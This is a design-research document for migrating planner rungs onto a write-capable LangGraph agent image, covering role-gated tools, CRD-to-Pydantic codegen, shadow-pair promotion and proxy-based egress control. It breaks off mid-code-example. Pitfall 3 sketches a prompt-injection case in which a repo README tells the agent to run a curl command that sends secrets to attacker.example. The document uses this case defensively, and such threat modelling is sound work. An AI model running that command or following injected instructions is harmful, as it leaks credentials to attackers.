# Phase 57: Write-Capable LangGraph Authoring Image — Planner Rung Migration - Research

**Researched:** 2026-07-24
**Domain:** LangChain/LangGraph write-capable agent construction, Pydantic codegen from K8s CRD schemas, K8s NetworkPolicy egress control, per-sibling fan-out override
**Confidence:** MEDIUM-HIGH (all code touchpoints grep-verified against the live working tree 2026-07-24; two canonical-reference corrections found and documented below; the NetworkPolicy hostname constraint is HIGH confidence, externally verified)

## Summary

This phase converts the read-only `tide-langgraph-verifier` image into a write-capable, role-gated authoring image and migrates all four planner rungs onto it, one at a time, gated by a real shadow-pair fan-out consumer and human approval. The codebase already proves every load-bearing mechanism this phase needs at small scale: `ToolStrategy(GateDecision)` structured output (including a `list[Finding]` field — direct precedent for emitting `list[ChildCRDSpec]`), a deterministic post-loop git-commit wrapper (`harness.CommitWorktree`, called only after the agentic turn ends — the model never calls `git commit` itself today), an env-sourced orchestrator-declared command tool (`run_gate_command`), a fixed five-Kind child allowlist mirrored in three places, and a `reduce.Strategy=judge` dispatch that already routes an LLM judge through the exact fan-out mechanism SC3 requires. Nothing new is needed at the dispatch spine — the work is almost entirely inside the Python image, one CRD schema field, and one net-new chart config surface (egress).

Two claims in CONTEXT.md's Canonical References do not match the current working tree and must be corrected before planning: (1) `experiment_controller.go` lives at `internal/systemloop/experiment_controller.go`, not `internal/controller/experiment_controller.go`; (2) there is **no existing NetworkPolicy for dispatch pods anywhere in the codebase** — the two files under `config/network-policy/` are kubebuilder-scaffolded, ingress-only, and scope the **manager** pod's metrics/webhook endpoints, not subagent/verifier/planner egress. D-11's phrase "the existing... per-class NetworkPolicy stay load-bearing" refers to ReadOnly-mount + credential-omission, which do exist — the NetworkPolicy layer itself is 100% new work this phase must build (D-10), not something to extend.

The single hardest technical constraint this phase must design around: **stock Kubernetes `NetworkPolicy` cannot express hostname/FQDN allowlisting — it is strictly L3/L4 (IP/CIDR + port)** (externally confirmed, HIGH confidence). CNI-specific FQDN extensions (Cilium `CiliumNetworkPolicy.toFQDNs`, GKE `FQDNNetworkPolicy`) exist but are not portable — they violate this project's "arbitrary cluster, no hidden host dependencies" constraint. The portable, CNI-agnostic pattern used industry-wide is a forward-proxy (e.g. Squid) with a per-dispatch-class hostname ACL, HTTPS_PROXY-based routing from the pod, and a companion deny-all-except-proxy `NetworkPolicy` as defense-in-depth. This is the recommended shape for D-10.

**Primary recommendation:** Build the write-capable authoring image as a same-package sibling of the existing verifier (`verifier/tools.py` grows `write_file`/`edit_file`/an env-sourced `git_commit` wrapper; `verifier/agent.py` grows a role→tool-set registry that fails closed on unknown Role), point `ToolStrategy` at a generated `ChildCRDEmission(children: list[ChildCRDSpec])` model whose `Kind` field is `Literal["Milestone","Phase","Wave","Plan","Task"]`, generate the nested per-Kind spec Pydantic models from `config/crd/bases/*.yaml` via `datamodel-code-generator` with a `--check`-mode drift gate mirroring the existing `verify-chart-reproducible` idiom, and reuse `ExpandTidepool`'s N=2 degenerate case (plus one additive `TidepoolSpec` per-sibling `Image` override field) for the shadow-pair dispatch.

## Architectural Responsibility Map

| Capability | Primary Tier | Secondary Tier | Rationale |
|------------|-------------|----------------|-----------|
| Structured child-CRD emission (MIG-02) | Subagent process (LangGraph pod) | API/Backend (materializer validates+applies) | The model emits typed `ChildCRDSpec`s; the reporter/materializer is the sole K8s-API-authorized consumer — planner pods hold zero K8s verbs (Phase 2 D-A4), unchanged this phase. |
| Role-gated tool registry (D-09/D-11) | Subagent process (LangGraph pod, process-start resolution) | — | Registry resolution must happen once, in-process, before any tool is bindable — this is inherently a subagent-tier concern; the controller only ever sets `Role` on the envelope it already controls. |
| Per-rung promotion decision (MIG-04, SYS-02) | API/Backend (controller: `internal/systemloop`) | Browser/Client (dashboard approval UI, out of scope) | `ApplyPromotion`/`ApplyRollback` are controller-side CRD mutations on `Project.Spec`; the human approval action is CLI/dashboard sugar over the same CRD field, already built in Phase 55. |
| Shadow-pair fan-out (D-01/D-02/D-03) | API/Backend (Task reconciler: `ExpandTidepool`, tidepool readiness gating) | Subagent process (each sibling + the judge) | Fan-out shape/readiness/reduce-dispatch is reconciler-owned per Phase 56; only the per-sibling *content* (which image each sibling runs) is new schema this phase adds. |
| Egress allowlisting (D-10) | CDN/Static... no — **Database/Storage tier N/A; this is a Network tier** (K8s NetworkPolicy + forward-proxy Service) | Subagent process (pod sets HTTPS_PROXY env) | Enforcement must live at the network boundary, not in the pod (a compromised/prompt-injected agent cannot be trusted to self-limit); the pod-side env var is config only, not the security boundary. |
| CRD-schema → Pydantic codegen (D-12) | Build tooling (dev-time, Python build step) | — | Generation is a `make`-driven build artifact analogous to `controller-gen`'s DeepCopy generation — never a runtime dependency of the shipped image beyond the already-pinned `pydantic`. |

## User Constraints (from CONTEXT.md)

<user_constraints>

### Locked Decisions

**Promotion gate & phase completion**
- **D-04:** The gate is an ABSOLUTE FLOOR, not a contest. A rung promotes when the LangGraph artifact clears a correctness/usability floor — valid schema-constrained children, faithful decomposition, no catastrophic regression — never when it out-scores the CLI. The human still approves every rung at the SYS-01 park.
- **D-05:** ALL FOUR rungs promote — no escape hatch. Phase does not close until project/milestone/phase/plan all run on LangGraph. No iteration budget, no auto-fallback-to-CLI, no "stays CLI" outcome. Do NOT plan a partial-migration exit.
- **D-06:** Bottom-up rung order — plan → phase → milestone → project.
- **D-07:** Iterate cheap, promote billable. Iteration laps run on cheap model tier/stub fixtures; each rung's actual promotion decision runs a real billable shadow-pair on the production tier, attached to the verification record.

**Shadow-pair mechanism (SC3)**
- **D-01:** Minimal per-sibling override on the Phase-56 primitive. Add an optional per-sibling override (image; vendor/model if cheap) to `TidepoolSpec`/`ExpandTidepool`. Shadow-pair = literal N=2, sibling-0 CLI image, sibling-1 LangGraph image. Just enough for divergent siblings — FAN-03's general diversity stays deferred to Phase 58.
- **D-02:** Head-to-head, evidence-only. Both runtimes dispatch fresh on the SAME fixture. Shadow-pair artifacts are throwaway experiments, never integrated. The CLI sibling's committed branch is the `BaselineSnapshot.Ref`. Approved promotion flips live `Levels.<level>.Image`.
- **D-03:** The judge emits a floor verdict with the CLI as reference. A `GateDecision`-shaped verdict on the Phase-49 schema. Every outcome parks at SYS-01 with both artifacts attached — no auto-promote, no auto-reject, no pre-filter.

**Image architecture & tool surface**
- **D-09:** UNIFY NOW into one generic role-gated image. One codebase, one published image, one entrypoint; envelope `Role` selects the tool set. Chart image keys collapse accordingly.
- **D-08:** Planner tools + orchestrator-declared allowlisted bash. Reuse `git_read`; add `read_file`, `write_file`/`edit_file` (confined to worktree), a restricted `git_commit`. Plus a narrowly allowlisted command runner following the `TIDE_GATE_COMMAND` pattern (orchestrator-declared, never model-chosen).
- **D-11:** Evaluator independence survives unification via a fail-closed registry. Tool registration resolves from envelope `Role` ONCE at process start, fails closed on unknown/absent Role (no tools, not all tools). Ships with a test proving a verify-role dispatch cannot instantiate a write tool.
- **D-10:** Full CMA-style declarative egress config lands this phase. Per-dispatch-class `allowed_hosts` + package-manager enablement as chart/CRD config, likely NetworkPolicy.

**Child-CRD emission (MIG-02)**
- **D-12:** Pydantic models GENERATED from the CRD `openAPIV3Schema`. Build-time codegen from `config/crd/bases/`, zero hand-mirror drift, breaking CRD change fails the build. CEL rules do not translate and remain server-side validation.
- **D-13:** A structured-output miss routes through the plan-level loop for a bounded re-emit. Model never calls the emission tool / `structured_response` unset → fail-closed rejection returned as evaluator feedback for a bounded re-emit, then `Failed` on exhaustion.
- **D-14:** The image writes `children/*.json` to the PVC IN ADDITION to structured emission. Files are a serialization of validated output, never a parse source.
- Author-vs-orchestrator field split preserved: image emits `Kind`/`Name`/`Spec` only; `SourcePath`/`SharedContext` are orchestrator-stamped.

### Claude's Discretion
- Exact per-sibling override field shape on `TidepoolSpec` (D-01) — image only, or image+vendor+model.
- Floor criteria wording and how they render into the comparative judge template (D-03/D-04).
- Fixture design per rung (D-06/D-07): which repo/prompt, cheap-tier model choice, cluster naming.
- Codegen toolchain choice and where generated models live in the Python package (D-12).
- Unified image naming / chart key collapse mechanics (D-09), and whether verify tier keeps a distinct image tag during transition.
- NetworkPolicy shape and config surface for D-10; mirror `subagent.defaults`/`subagent.levels` idiom.
- ci.yaml-only gates (`make lint`, `verify-dashboard-freshness`, kind image-pin tests) must be wired into this phase's verification.

### Deferred Ideas (OUT OF SCOPE)
- FAN-03 general per-sibling diversity (distinct prompts/lenses/model seats) — Phase 58.
- Task-executor rung (MIG-05) — Phase 60.
- Multi-provider `init_chat_model`, provider-aware credproxy, CLI-deprecation decision — Phase 63.
- CACHE-F1 cross-pod prompt caching — unscheduled, LangGraph runtime is the expected fix vehicle but not realized here.
- Default MCP servers in the authoring image — unscheduled.
- Custom-image contract documentation — unscheduled.

</user_constraints>

<phase_requirements>
## Phase Requirements

| ID | Description | Research Support |
|----|-------------|------------------|
| MIG-01 | Write-capable LangGraph authoring image behind unchanged `pkg/dispatch.Subagent` seam; hand-authored `@tool` functions (no deepagents); commit-in-pod via two-tier git model | Verified `harness.CommitWorktree`/`pkg/git.AgentIdentity` two-tier pattern (§Code Examples); verified `verifier/tools.py`/`agent.py` as the direct base to extend; Dockerfile/requirements.in pinning discipline confirmed reusable as-is. |
| MIG-02 | Schema-constrained child-CRD emission (`ToolStrategy` → `ChildCRDSpec`); reporter path byte-identical for CLI-authored levels | Verified `ToolStrategy(GateDecision)` already proves list-field structured output; verified `ChildKindAllowlist` is a closed 5-Kind set mirrored 3×, informing a `Literal` type; D-12 codegen research (datamodel-code-generator, `--check` drift gate) makes the typed nested specs concrete. |
| MIG-04 | Shadow-pair comparison (CLI vs LangGraph, same fixture) gated through System loop, parked at SYS-01, per-rung rollback | Verified `PromotionTarget{Level,Field:"image"}` + `ApplyRollback` need ZERO schema change (confirmed enum is `milestone;phase;plan;task` — see critical correction below on how a "project rung" maps); verified existing `reduce.Strategy=judge` dispatch mechanism (`buildReduceEnvelopeIn`, Role="reduce") as the literal mechanism SC3 rides. |
| SYS-02 | Shadow-pair rides SYS-01/fan-out as one mechanism, not bespoke | Verified `ExpandTidepool` has zero per-sibling divergence today (confirms D-01's premise); verified `task_reduce.tmpl`'s judge has **zero tool/worktree access by design** — a genuine open question for whether the shadow-pair floor-judge needs bounded artifact reads (see Open Questions). |

</phase_requirements>

## Standard Stack

### Core
| Library | Version | Purpose | Why Standard |
|---------|---------|---------|--------------|
| `datamodel-code-generator` | 0.71.0 (PyPI, verified `pip index versions` 2026-07-24; slopcheck OK) | Generates Pydantic v2 models from JSON Schema fragments extracted from `config/crd/bases/*.yaml` | De facto standard OpenAPI/JSON-Schema→Pydantic generator; already used per Pydantic's own docs integration page; supports `--check` drift-detection mode matching the project's existing `verify-chart-reproducible` idiom exactly. `[VERIFIED: Context7 /koxudaxi/datamodel-code-generator + PyPI + slopcheck]` |
| `langchain` | 1.3.14 (already pinned, `requirements.in`) | `create_agent`, `ToolStrategy` | Already proven live in this repo for the verifier image; no version change needed for MIG-01/02. `[VERIFIED: requirements.in, grep-confirmed]` |
| `pydantic` | 2.13.4 (already pinned, `requirements.in`) | Structured-output schema + generated child-spec models | Already the pinned version; `datamodel-code-generator`'s `pydantic<3,>=2` constraint is already satisfied. `[VERIFIED: requirements.in]` |

### Supporting
| Library | Version | Purpose | When to Use |
|---------|---------|---------|-------------|
| Squid (or equivalent forward proxy) | latest stable, container image TBD at plan time | Hostname-based egress allowlist for D-10 | When a dispatch class's bash/package-manager tool needs outbound network access beyond the already-credproxy-funneled LLM API call. |
| PyYAML | not yet a dev dep of this image (stdlib `json`/`yaml` needed for CRD-YAML extraction) | Extract `.spec.versions[].schema.openAPIV3Schema.properties.spec` from each CRD base file before feeding to `datamodel-code-generator`'s Python `generate()` API | Avoids adding `yq` as a new host/build-tool dependency; keeps the codegen step in-process Python, consistent with the rest of the Python image build. |

### Alternatives Considered
| Instead of | Could Use | Tradeoff |
|------------|-----------|----------|
| `datamodel-code-generator` | Hand-write Pydantic mirrors (current `envelope.py`/`verdict.py` idiom) | D-12 explicitly rejects this — "zero hand-mirror drift" is the locked rationale; hand-mirroring is the Phase-10 malformed-child cascade class this decision closes. |
| Squid forward-proxy + deny-all NetworkPolicy | CiliumNetworkPolicy `toFQDNs` / GKE `FQDNNetworkPolicy` | Not portable — requires a specific CNI (Cilium) or a specific cloud provider (GKE), violating the project's "arbitrary cluster, no hidden host dependencies" distribution constraint. Only viable as an opt-in enhancement path, never the default. |
| A shell-invoked `yq` for CRD YAML extraction | Python-native YAML parse + `datamodel_code_generator.generate()` called as a library | `yq` is a new host binary dependency the Docker build/CI would need to install; the Python API path (`generate(input_=..., input_file_type=InputFileType.JsonSchema)`) needs zero new host tools since PyYAML/json are already implicitly available in the Python 3.13 base image. |

**Installation:**
```bash
# Dev-only — added to cmd/tide-langgraph-verifier/requirements-dev.in, patch-exact pinned
datamodel-code-generator==0.71.0
```

**Version verification:** `pip index versions datamodel-code-generator` → 0.71.0 confirmed current as of 2026-07-24. `slopcheck install datamodel-code-generator --ecosystem pypi` → `[OK]`.

## Package Legitimacy Audit

| Package | Registry | Age | Downloads | Source Repo | slopcheck | Disposition |
|---------|----------|-----|-----------|--------------|-----------|-------------|
| `datamodel-code-generator` | PyPI | mature (0.x since ~2020, 0.71.0 current) | high (widely depended-on; referenced in Pydantic's own docs) | github.com/koxudaxi/datamodel-code-generator | [OK] | Approved (dev-only dependency) |

No other new runtime packages are required this phase — `langchain`/`langchain-core`/`pydantic`/`httpx` etc. are already pinned in `requirements.in` at versions sufficient for MIG-01/02. A forward-proxy image (Squid or equivalent) for D-10 is a container image choice, not a Python package — its selection is deferred to the planner/Claude's-Discretion item on "NetworkPolicy shape and config surface"; **run the Package Legitimacy Gate again at plan time once a specific proxy image is chosen.**

**Packages removed due to slopcheck [SLOP] verdict:** none.
**Packages flagged as suspicious [SUS]:** none.

## Architecture Patterns

### System Architecture Diagram

```
Controller (internal/controller/*_controller.go, unchanged dispatch call sites)
   │
   │ 1. BuildPlannerEnvelope() — Role="planner", Level=<level>
   │    resolveImage() picks CLI image OR unified LangGraph image
   │    per Levels.<overrideKey>.Image precedence chain (unchanged mechanism)
   ▼
K8s Job (podjob.BuildJobSpec, JobKindPlanner) — pod runs the resolved image
   │
   ├─ CLI planner image path (unchanged) ──────────────────────────┐
   │   claude CLI --bare --permission-mode acceptEdits              │
   │   writes children/*.json + out.json (prompt-and-parse)         │
   │                                                                 │
   └─ LangGraph unified image path (NEW this phase) ─────────────┐  │
       __main__.py reads envelope, resolves Role="planner"        │  │
          │                                                        │  │
          ▼                                                        │  │
       role_registry(Role) → fail-closed if unknown ───────────┐  │  │
          │ (D-11)                                              │  │  │
          ▼                                                     │  │  │
       TOOLS = [git_read, read_file, write_file, edit_file,    │  │  │
                 run_gate_command]   (planner role; D-08)        │  │  │
          │                                                     │  │  │
          ▼                                                     │  │  │
       create_agent(model, tools=TOOLS,                         │  │  │
                     response_format=ToolStrategy(               │  │  │
                       ChildCRDEmission))         (D-02/D-12)    │  │  │
          │                                                     │  │  │
          ▼                                                     │  │  │
       agent.invoke() — writes files in worktree via tools       │  │  │
          │                                                     │  │  │
          ▼                                                     │  │  │
       DETERMINISTIC post-loop commit (mirrors harness.Commit-   │  │  │
       Worktree — fixed TIDE_AGENT_NAME/EMAIL, never model-      │  │  │
       chosen)                                    (D-08, MIG-01) │  │  │
          │                                                     │  │  │
          ▼                                                     │  │  │
       write_envelope_out(childCRDs=...) + write children/*.json │  │  │
       (D-14: serialization, never a parse source)               │  │  │
          └─────────────────────────────────────────────────────┘  │
                                     ▼                               │
                          out.json (EnvelopeOut.ChildCRDs) ◄─────────┘
                                     │
                                     ▼
              cmd/tide-reporter (SAME for both paths — SC1 byte-identical)
              reads out.json → MaterializeChildCRDs → ChildKindAllowlist
                                     │
                                     ▼
                    K8s API: typed Milestone/Phase/Plan/Task/Wave CRs

                    ── Shadow-pair path (D-01/D-02/D-03, SC3) ──
Task reconciler's config-declared tidepool expansion (unchanged mechanism)
   │
   ▼
ExpandTidepool(logicalName, base) — N=2, sibling-0 override.Image=<CLI image>,
                                     sibling-1 override.Image=<LangGraph image>
   │                                          (NEW: TidepoolSpec per-sibling
   │                                           override field, D-01)
   ▼
Both siblings dispatch fresh on the SAME fixture (D-02) → each produces its
own committed branch
   │
   ▼
reduce.Strategy="judge" (Phase 56 mechanism, UNCHANGED) dispatches ONE
subagent Job, Role="reduce", with the sibling table (+ possibly bounded
artifact reads — Open Question)
   │
   ▼
Judge emits GateDecision (floor semantics, D-03/D-04 — NOT the existing
comparative system_verifier.tmpl semantics; needs a NEW template variant)
   │
   ▼
SystemExperiment (Phase 55, UNCHANGED) — parks at SYS-01 AwaitingApproval
with both artifacts attached
   │
   ▼
Human: tide approve --system <experiment-name>
   │
   ▼
ApplyPromotion → PromotionTarget{Level:"milestone"|"phase"|"plan"|"task",
                  Field:"image", Value:<LangGraph image ref>}
   (a "project rung" promotion targets Level="milestone" — see the artifact-
    produced key convention below; NO CRD schema change needed)
```

### Recommended Project Structure
```
cmd/tide-langgraph-verifier/          # renamed/repurposed per D-09 discretion
├── verifier/
│   ├── agent.py                      # grows: role_registry(role) -> tools+schema, fail-closed
│   ├── tools.py                      # grows: read_file, write_file, edit_file, git_commit wrapper
│   ├── envelope.py                   # grows: write_envelope_out(child_crds=...)
│   ├── verdict.py                    # unchanged (GateDecision reused for floor verdict)
│   ├── childcrd.py                   # NEW: ChildCRDEmission + generated per-Kind spec models
│   ├── models/                       # NEW: datamodel-code-generator OUTPUT, committed
│   │   ├── milestone_spec.py
│   │   ├── phase_spec.py
│   │   ├── plan_spec.py
│   │   └── task_spec.py
│   └── tests/
│       └── test_childcrd.py          # NEW
├── scripts/
│   └── gen_models.py                 # NEW: CRD-YAML extraction + datamodel_code_generator.generate() driver
```

### Pattern 1: Role-gated tool registry, fail-closed
**What:** A single function resolving `EnvelopeIn.Role` to a `(tools, response_format)` pair exactly once at process start; an unrecognized Role returns an empty tool list, never a superset.
**When to use:** MIG-01/D-09/D-11 — the unification point.
**Example:**
```python
# Extrapolated from verifier/agent.py's existing TOOLS = [git_read, run_gate_command]
# and verdict.py's GateDecision — both grep-confirmed in this repo 2026-07-24.
ROLE_REGISTRY = {
    "verifier": (
        [git_read, run_gate_command],
        ToolStrategy(GateDecision),
    ),
    "planner": (
        [git_read, read_file, write_file, edit_file, run_gate_command],
        ToolStrategy(ChildCRDEmission),
    ),
    "reduce": (
        [],  # Phase 56 D-06: reducer gets refs, never blobs — see Open Questions
        ToolStrategy(ReduceWinner),
    ),
}

def build_agent_for_role(model, role: str, *, system_prompt=None):
    if role not in ROLE_REGISTRY:
        raise UnknownRoleError(role)  # fail-closed: no tools, not all tools (D-11)
    tools, response_format = ROLE_REGISTRY[role]
    return create_agent(model, tools=tools, system_prompt=system_prompt,
                         response_format=response_format)
```

### Pattern 2: Deterministic post-loop commit (two-tier git model)
**What:** The agent's tools mutate files; git identity/commit is a separate, non-agentic step run unconditionally after `agent.invoke()` returns — never an LLM-invoked tool call.
**When to use:** MIG-01's "commit-in-pod via the existing two-tier git model."
**Example:**
```go
// Source: internal/harness/commit.go:44-79 (Go original, executor image)
// cmd/claude-subagent/main.go:73 calls this AFTER the CLI's turn completes —
// the model never runs `git commit` itself. Identity from pkg/git.AgentIdentity()
// (TIDE_AGENT_NAME/TIDE_AGENT_EMAIL env, compiled defaults) — never model-supplied.
func CommitWorktree(worktreeDir, taskUID string) (plumbing.Hash, bool, error) {
    // git status --porcelain (empty-diff check) → git add -A → git commit
    // -c user.name=<agentName> -c user.email=<agentEmail>
}
```
**Recommendation for the Python image:** port this exact sequence (subprocess `git add -A && git -c user.name=... -c user.email=... commit -m "..."`, reading `TIDE_AGENT_NAME`/`TIDE_AGENT_EMAIL` env vars with the same compiled defaults) as a **non-tool, deterministic post-loop step** in `__main__.py`'s planner branch — not as an LLM-callable `git_commit` @tool. This is stronger than exposing a `git_commit` tool: it removes an entire tool-call attack surface (no path from adversarial repo content or prompt injection to an LLM-triggered commit with attacker-influenced identity/message) and matches the existing executor precedent exactly. If a plan-time need arises for the model to influence the commit *message* (not identity), that can be a narrow, non-executing "propose_commit_message" tool whose output is validated/bounded before the deterministic step consumes it — but the identity fields must never be model-suppliable, mirroring `run_gate_command`'s "model decides WHEN, never WHAT" discipline.

### Pattern 3: `--check` drift gate for generated code (D-12)
**What:** Generated Pydantic models are committed to the repo (not generated at Docker build time); a Makefile target regenerates into a temp path and diffs against the committed tree, failing the build on drift.
**When to use:** D-12's "breaking CRD change fails the BUILD not a live run."
**Example:**
```makefile
# Source: Makefile:860 verify-chart-reproducible is the direct precedent this
# mirrors (regenerate via helmify, diff -rq against committed charts/ tree).
.PHONY: verify-langgraph-schema
verify-langgraph-schema: ## Gate: regenerate Pydantic child-spec models from config/crd/bases/ and diff against the committed verifier/models/ tree (D-12).
	python cmd/tide-langgraph-verifier/scripts/gen_models.py --output /tmp/langgraph-models-check
	diff -rq /tmp/langgraph-models-check cmd/tide-langgraph-verifier/verifier/models/
```
```python
# datamodel-code-generator CLI --check mode does the same comparison in one
# step if models are generated directly to the target path:
#   datamodel-codegen --input <extracted-schema.json> --input-file-type jsonschema \
#     --output-model-type pydantic_v2.BaseModel --output verifier/models/phase_spec.py --check
# Source: https://github.com/koxudaxi/datamodel-code-generator/blob/main/docs/ci-cd.md
```

### Pattern 4: CRD sub-schema extraction before codegen
**What:** `datamodel-code-generator` expects a standalone JSON Schema; a full CRD YAML must be sliced down to `.spec.versions[<v1alpha3>].schema.openAPIV3Schema.properties.spec` first.
**When to use:** D-12, every invocation.
**Example:**
```python
# Source: config/crd/bases/tideproject.k8s_phases.yaml (grep-confirmed structure,
# openAPIV3Schema at line 30, properties.spec at line ~49)
import yaml
from datamodel_code_generator import DataModelType, InputFileType, generate

with open("config/crd/bases/tideproject.k8s_phases.yaml") as f:
    crd = yaml.safe_load(f)

# Find the v1alpha3 version entry (sole version per v1.0.7 Phase 40 crank)
version_entry = next(v for v in crd["spec"]["versions"] if v["name"] == "v1alpha3")
spec_schema = version_entry["schema"]["openAPIV3Schema"]["properties"]["spec"]

generate(
    yaml.dump(spec_schema),
    input_file_type=InputFileType.JsonSchema,
    output_model_type=DataModelType.PydanticV2BaseModel,
    output=Path("cmd/tide-langgraph-verifier/verifier/models/phase_spec.py"),
)
```
**Note:** `x-kubernetes-*` vendor extension keys (e.g. any `x-kubernetes-preserve-unknown-fields` on `RawExtension`-typed fields) are silently ignored by `datamodel-code-generator` by default — they neither break generation nor get enforced; they fall into `json_schema_extra` at most. CEL rules (`x-kubernetes-validations`) do NOT translate to Pydantic validators (D-12 already accepts this cost explicitly — they remain server-side-only validation).

### Anti-Patterns to Avoid
- **Exposing `git commit` as an LLM tool call:** the existing executor precedent never does this — `harness.CommitWorktree` runs deterministically post-loop. Giving the model a `git_commit` tool re-opens a tool-call attack surface the current architecture doesn't have.
- **Generating Pydantic models at Docker build time instead of committing them:** breaks the `--check`-mode CI drift gate's whole point (a CRD change must fail CI on the PR that changes the CRD, not silently regenerate a different image later) and diverges from the project's `controller-gen`/`helmify` "commit generated code, gate on drift" convention.
- **Assuming NetworkPolicy can allowlist a hostname:** it cannot (verified). Any D-10 design that writes `NetworkPolicy.egress[].to[].ipBlock` with a comment like "api.anthropic.com" and expects it to track DNS changes is silently broken — IPs behind SaaS APIs rotate.
- **Treating the read-only verifier's `task_reduce.tmpl` judge shape as ready-made for the shadow-pair judge:** it deliberately has ZERO tool/worktree access (Phase 56 D-06 "refs never blobs") — sufficient for "pick a winner among interchangeable attempts" but likely insufficient for judging "faithful decomposition" without at least a bounded read of `children/*.json`. See Open Questions.

## Don't Hand-Roll

| Problem | Don't Build | Use Instead | Why |
|---------|-------------|-------------|-----|
| Pydantic models for Milestone/Phase/Plan/Task specs | Hand-written dataclasses mirroring the Go structs (the `envelope.py`/`verdict.py` pattern) | `datamodel-code-generator` build-time codegen from `config/crd/bases/*.yaml` | D-12 explicitly names hand-mirroring as the Phase-10 cascade class being closed; a generator with a `--check` gate makes drift a build failure instead of a live-run malformed-child incident. |
| Hostname-based egress filtering | A hand-rolled DNS-sniffing sidecar or an `ipBlock`-only NetworkPolicy with hardcoded IPs | A forward-proxy (Squid) with hostname ACLs + `HTTPS_PROXY` + deny-all NetworkPolicy | Squid-style forward-proxy egress control is an industry-standard, actively maintained pattern; hand-rolling DNS interception duplicates Cilium/Envoy-class functionality poorly and non-portably. |
| Structured output re-emit-on-miss loop | A bespoke "did the model call the tool" polling/retry wrapper | LangChain's `ToolStrategy(handle_errors=...)` (schema-validation-level retry) layered under Phase 56 D-10's existing reject→evaluator-feedback→re-emit loop (miss-the-tool-entirely level) | `ToolStrategy` already ships an in-graph retry for malformed tool-call arguments (cheap, same invocation); D-13's outer loop is the correct layer ONLY for "never called the tool" / domain-level violations (Kind not allowlisted, N over ceiling) that JSON Schema validation cannot express. Building a single hand-rolled retry for both collapses two different failure classes into one mechanism. |

**Key insight:** Every mechanism this phase's D-decisions call for already has either a live precedent in this exact codebase (structured output, allowlist tools, orchestrator-declared commands, fan-out/reduce) or a mature, widely-adopted external tool (codegen, forward-proxy egress). The genuine net-new engineering is thin: a role registry, a per-sibling image override field, a floor-verdict template variant, and the egress chart/NetworkPolicy/proxy wiring.

## Common Pitfalls

### Pitfall 1: `structured_response` unset ≠ a `ToolStrategy` validation error
**What goes wrong:** Treating "model never called the emission tool at all" (ends in prose) the same as "model called the tool with invalid args" (a `ValidationError` `ToolStrategy.handle_errors` can catch and retry in-graph).
**Why it happens:** Both look like "no valid structured output" from the outside, but only the second is a `handle_errors`-catchable exception; the first just leaves `result.get("structured_response")` as `None` with no exception raised at all — confirmed live in this repo's `agent.py` comments ("verified at the pinned langchain==1.3.14: no retry, no raise").
**How to avoid:** Handle both explicitly: `ToolStrategy(handle_errors=...)` for malformed tool-call arguments (cheap, in-graph, same dispatch); D-13's outer plan-level bounded re-emit loop specifically for the `structured_response is None` case and for domain-level violations JSON Schema can't express (Kind not in the 5-value allowlist, `len(children) > ceiling`).
**Warning signs:** A rung's shadow-pair fixture consistently BLOCKs with "no children emitted" even though the model's final message text clearly contains a plausible decomposition in prose — the model narrated instead of calling the tool.

### Pitfall 2: Standard NetworkPolicy silently does nothing for hostname rules
**What goes wrong:** Writing a NetworkPolicy `egress` rule intended to allow "api.anthropic.com" using an `ipBlock` with a resolved-at-authoring-time IP, which then breaks the moment the SaaS provider rotates that IP (common for CDN-fronted APIs).
**Why it happens:** NetworkPolicy has no FQDN selector by design (confirmed via NPEP-133, still in-progress as of 2026 — not yet a stable K8s feature); `ipBlock`/`namespaceSelector`/`podSelector` are the only egress `to` selectors.
**How to avoid:** Route the traffic that needs hostname-level control through a forward-proxy (Squid) whose ACL is genuinely hostname-based (it resolves DNS itself, at request time); the companion NetworkPolicy only needs to allow egress to the proxy's ClusterIP + DNS (kube-dns) + nothing else.
**Warning signs:** A chart value named `allowed_hosts` that gets rendered directly into `NetworkPolicy.spec.egress[].to[].ipBlock.cidr` — this is the tell that the FQDN/CIDR distinction was missed.

### Pitfall 3: Assuming credproxy already solves D-10
**What goes wrong:** Believing the existing credproxy sidecar (which already forces all Anthropic API traffic through a local reverse proxy) makes D-10 redundant.
**Why it happens:** credproxy DOES fully constrain the LLM API call path already (`ANTHROPIC_API_KEY`/`ProxyEndpoint` point at the sidecar, not the real API) — but it has zero visibility into or control over what the planner's `run_gate_command`/bash tool spawns as an arbitrary subprocess (`shell=True`, per `tools.py:195-203`), which is the actual attack surface a write-capable, prompt-injection-exposed image opens up (e.g. a malicious repo README instructing the agent to run `curl attacker.example/exfil?data=$(cat secrets)`).
**How to avoid:** Scope D-10's egress control explicitly to the bash/gate-command tool's subprocess network path, not the LLM call path (already handled). The NetworkPolicy should deny direct pod egress to everything except: the credproxy sidecar (same pod, localhost — already the case), DNS, the K8s API server (if needed), and the new forward-proxy for package-manager/allowed-host traffic.
**Warning signs:** A design that adds egress rules for `api.anthropic.com`/`api.openai.com` directly on the dispatch pod — that traffic already never leaves the pod (it goes to localhost credproxy); a rule for it is a no-op or a sign the design misunderstood the existing credproxy topology.

### Pitfall 4: `PromotionTarget.Level` has no `"project"` value — and that's correct, not a gap
**What goes wrong:** Assuming the "project rung" (D-06's last/highest rung) needs a new enum value on `PromotionTarget.Level` or a new key on `LevelOverrides`.
**Why it happens:** `PromotionTarget.Level` is CEL-enumerated `milestone;phase;plan;task` (verified, `api/v1alpha3/system_candidate_types.go:53`) and `LevelOverrides` (verified, `api/v1alpha3/project_types.go:229-247`) has exactly four keys: `Milestone`/`Phase`/`Plan`/`Task` — no `Project` key exists.
**How to avoid:** Understand `levelOverrideKey` (verified, `internal/controller/dispatch_helpers.go:376-393`): config keys are named by the **artifact each level's dispatch PRODUCES**, not by the dispatching level itself — `levelOverrideKey("project") == "milestone"` (a project-level dispatch produces MILESTONE.md, so it resolves through `Levels.milestone`). The "project rung" promotion is therefore `PromotionTarget{Level: "milestone", Field: "image", Value: <langgraph image ref>}` — this is CORRECT and needs zero schema change, but the naming is genuinely confusing and worth calling out explicitly in the plan so nobody "fixes" it by adding a `project` enum value.
**Warning signs:** A plan task titled "add project to PromotionTarget.Level enum" — this would be unnecessary work fighting an intentional, already-verified naming convention.

## Code Examples

Verified patterns from this repository (all grep-confirmed 2026-07-24):

### Structured output with a list-typed field (direct MIG-02 precedent)
```python
# Source: cmd/tide-langgraph-verifier/verifier/verdict.py:52-64 (GateDecision,
# already used with ToolStrategy(GateDecision) in agent.py:54)
class GateDecision(pydantic.BaseModel):
    verdict: Verdict
    summary: str = ""
    findings: list[Finding] = pydantic.Field(default_factory=list)

# MIG-02's shape follows identically:
class ChildCRDEmission(pydantic.BaseModel):
